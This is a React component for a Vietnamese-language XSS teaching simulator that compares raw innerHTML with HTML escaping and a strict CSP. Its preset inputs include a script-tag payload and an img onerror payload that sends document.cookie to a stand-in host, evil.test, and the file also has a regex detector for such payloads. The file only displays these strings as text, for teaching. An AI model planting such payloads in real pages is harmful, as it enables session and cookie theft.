import { useState } from 'react';
import { ShieldAlert, ShieldCheck, Code2 } from 'lucide-react';

export function escapeHtml(input: string): string {
  return input
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

export function containsXssPayload(input: string): boolean {
  return /<\s*script\b|on\w+\s*=|javascript:/i.test(input);
}

const PRESETS = [
  { label: 'Bình luận thường', value: 'Shop giao hàng rất nhanh, đóng gói cẩn thận!' },
  { label: 'Thử <script>', value: '<script>alert("Đánh cắp Cookie!")</script>' },
  { label: 'Thử <img onerror>', value: '<img src="x" onerror="fetch(\'https://evil.test?c=\'+document.cookie)">' },
];

type DefenseMode = 'unsafe' | 'escaped' | 'csp';

export function XssDemoSim() {
  const [comment, setComment] = useState(PRESETS[1].value);
  const [mode, setMode] = useState<DefenseMode>('unsafe');

  const hasAttack = containsXssPayload(comment);
  const escaped = escapeHtml(comment);
  const exploited = mode === 'unsafe' && hasAttack;

  return (
    <div className="card-framed p-5 space-y-4">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="font-mono-ui text-xs font-bold uppercase tracking-wider text-[var(--ink-primary)] flex items-center gap-2">
          <Code2 className="w-4 h-4 text-[var(--text-link)]" />
          Mô phỏng: Tấn công XSS & Phòng thủ Escape + CSP (An toàn 100%)
        </div>
        <div className="flex flex-wrap gap-1.5">
          {PRESETS.map((p) => (
            <button
              key={p.label}
              type="button"
              onClick={() => setComment(p.value)}
              className="px-2 py-1 rounded-lg border border-[var(--border-subtle)] bg-[var(--bg-surface)] hover:border-[var(--border-strong)] font-mono-ui text-[11px] text-[var(--ink-primary)] cursor-pointer"
            >
              {p.label}
            </button>
          ))}
        </div>
      </div>

      {/* Mode toggle */}
      <div className="grid sm:grid-cols-3 gap-2 font-mono-ui text-xs">
        {(
          [
            { id: 'unsafe', label: '1. innerHTML (Nguy hiểm!)', desc: 'Chèn thẳng chuỗi user nhập vào DOM' },
            { id: 'escaped', label: '2. Escape HTML / textContent', desc: 'Biến < > thành &lt; &gt; trước khi vẽ' },
            { id: 'csp', label: '3. Escape + CSP Strict', desc: 'Cấm inline script ở tầng Trình duyệt' },
          ] as const
        ).map((m) => (
          <button
            key={m.id}
            type="button"
            onClick={() => setMode(m.id)}
            className={`p-3 rounded-xl border text-left cursor-pointer transition ${
              mode === m.id
                ? 'bg-[var(--accent-blue)] border-[var(--border-strong)] text-[var(--ink-primary)] font-bold'
                : 'bg-[var(--bg-surface)] border-[var(--border-subtle)] text-[var(--ink-secondary)]'
            }`}
          >
            <div>{m.label}</div>
            <div className="text-[10px] font-sans font-normal opacity-80 mt-0.5">{m.desc}</div>
          </button>
        ))}
      </div>

      {/* Input */}
      <div className="space-y-1.5">
        <label className="block font-mono-ui text-[11px] font-bold text-[var(--ink-muted)]">
          Nội dung người dùng nhập vào ô Bình luận:
        </label>
        <input
          type="text"
          value={comment}
          onChange={(e) => setComment(e.target.value)}
          aria-label="Nhập nội dung bình luận thử nghiệm XSS"
          className="w-full px-3 py-2 rounded-lg border border-[var(--border-strong)] bg-[var(--bg-elevated)] font-mono-ui text-xs text-[var(--ink-primary)]"
        />
      </div>

      {/* Raw HTML sent to browser */}
      <div className="rounded-xl p-3 bg-[var(--bg-code)] border border-[var(--border-subtle)] font-mono-ui text-xs space-y-1">
        <div className="text-[10px] uppercase tracking-wider text-[var(--ink-muted)]">
          Chuỗi HTML gửi xuống trình duyệt
        </div>
        <pre className="m-0 whitespace-pre-wrap break-all text-[var(--ink-primary)]">
          {mode === 'unsafe' ? `<div class="comment">${comment}</div>` : `<div class="comment">${escaped}</div>`}
        </pre>
        {mode === 'csp' && (
          <div className="text-[11px] text-[var(--text-success)] pt-1">
            Header: Content-Security-Policy: default-src &apos;self&apos;; script-src &apos;nonce-a91f&apos;; object-src &apos;none&apos;
          </div>
        )}
      </div>

      {/* Verdict */}
      <div
        className={`rounded-xl p-3.5 border text-xs sm:text-sm flex items-start gap-2.5 ${
          exploited
            ? 'bg-[var(--accent-rose-soft)] border-rose-600'
            : 'bg-[var(--accent-mint-soft)] border-emerald-600'
        }`}
      >
        {exploited ? (
          <ShieldAlert className="w-5 h-5 shrink-0 text-[var(--text-danger)] mt-0.5" />
        ) : (
          <ShieldCheck className="w-5 h-5 shrink-0 text-[var(--text-success)] mt-0.5" />
        )}
        <div className="space-y-1">
          {exploited ? (
            <>
              <div className="font-mono-ui text-xs font-bold text-[var(--text-danger)]">
                ⚠ GIẢ LẬP CẢNH BÁO: MÃ JAVASCRIPT ĐỘC ĐÃ CHẠY!
              </div>
              <div className="text-[var(--ink-primary)]">
                Trình duyệt tưởng chuỗi bạn gõ là thẻ HTML/JS thật nên thực thi luôn! (Đây chỉ là hộp giả lập an toàn, không chạy script thật).
              </div>
            </>
          ) : (
            <>
              <div className="font-mono-ui text-xs font-bold text-[var(--text-success)]">
                ✓ AN TOÀN! Trình duyệt chỉ hiển thị đúng văn bản thuần:
              </div>
              <div className="p-2 rounded bg-[var(--bg-card)] border border-[var(--border-subtle)] font-mono-ui text-xs break-all text-[var(--ink-primary)]">
                {comment}
              </div>
            </>
          )}
        </div>
      </div>
    </div>
  );
}
